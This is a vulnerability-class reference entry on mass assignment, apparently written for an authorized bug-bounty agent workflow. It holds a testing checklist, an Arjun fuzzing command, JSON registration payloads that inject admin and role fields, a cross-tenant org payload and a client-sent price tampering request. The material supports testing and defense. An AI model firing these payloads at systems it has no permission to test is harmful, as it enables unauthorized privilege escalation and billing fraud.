# Mass Assignment / Over-posting — vuln-class knowledge base

> Distilled 2026-11-09 from skills2 corpus + writeups corpus. Reference material only —
> NOT a confirmed finding. Promote any specific instance through the normal Exploitability
> Gate (AGENTS.md §10) before reporting.

## Attacker Model
Any endpoint that binds a JSON/form body directly to a model/struct (registration, profile
update, team-invite, checkout) without an explicit allow-list is a candidate. Attacker adds
fields the UI never exposes but the backend model happens to have (`role`, `isAdmin`, `price`,
`verified`).

## Testing Checklist
- [ ] Baseline every write endpoint (POST/PUT/PATCH) with the documented body only
- [ ] Re-send with every privilege/boolean field name variant from the payload library below added
- [ ] Try the field at every casing variant (`admin`, `Admin`, `ADMIN`, `isAdmin`, `is_admin`)
- [ ] Try nesting the extra field one level deep (`{"profile":{"role":"admin"}}`) — some frameworks only strip top-level unknown fields
- [ ] On registration specifically: test org/tenant fields (`org`, `tenant_id`, `company`) for cross-tenant injection, not just privilege fields
- [ ] Discover hidden field names from the official mobile app binary (`strings`/apktool) or JS bundles: `grep -E "fields=|expand=|include="` and from API docs/OpenAPI/Swagger schemas if exposed
- [ ] Automate with Arjun against the same endpoint: `arjun --headers "Content-Type: application/json" -u https://target/api/register -m JSON --include='{$arjun$}'`

## Technique / Payload Library
Registration-time privilege escalation (try each independently, one field per request):
```json
{"username":"x","email":"x@x.com","password":"P1!","admin": true}
{"username":"x","email":"x@x.com","password":"P1!","ADMIN": true}
{"username":"x","email":"x@x.com","password":"P1!","isadmin": true}
{"username":"x","email":"x@x.com","password":"P1!","ISADMIN": true}
{"username":"x","email":"x@x.com","password":"P1!","Admin": true}
{"username":"x","email":"x@x.com","password":"P1!","role": "admin"}
{"username":"x","email":"x@x.com","password":"P1!","role": "ADMIN"}
{"username":"x","email":"x@x.com","password":"P1!","role": "administrator"}
{"username":"x","email":"x@x.com","password":"P1!","user_priv": "administrator"}
{"username":"x","email":"x@x.com","password":"P1!","user_priv": "admin"}
{"username":"x","email":"x@x.com","password":"P1!","admin": 1}
```
Cross-tenant org injection at registration:
```json
{"username":"x","email":"x@x.com","password":"P1!","org": "CompanyA"}
```
Classic root-cause shape (server code):
```javascript
User.update(req.body)   // body contains {"role":"admin"} -> privilege escalation
```
Price/quantity fields via the same mechanism (treat as mass assignment, not just business logic):
```
PUT /v2/seats  {"price": 1}     // server trusts client-sent price instead of looking up by plan_id
```

## Known False-Positive Patterns
- Extra field accepted in the request but silently ignored / overwritten server-side on the
  next read — verify the privilege change persists and is reflected in a SEPARATE subsequent
  authenticated request, not just echoed back in the same response.

## Evidence Requirements
Request with the injected field + response/second-request proof that the privilege or price
value actually changed server-side (not just echoed).

## Related Writeups
- `direct-object-reference-idor-mass-assignment-response-to-request-injection-admin` (#506, ngalongc) — mass assignment chained with IDOR to admin escalation.
- Krisp `PUT /v2/seats` price-field mass assignment (H1 #1446090, via skills2 hunt-business-logic) — billing engine trusted a client-sent `price` instead of the plan_id lookup.

## Sources
skills2: `Mass Assignment/Mass.md`, `register vulnerability/register.md`, `web2-vuln-classes/SKILL.md` §12, `hunt-business-logic/SKILL.md`.
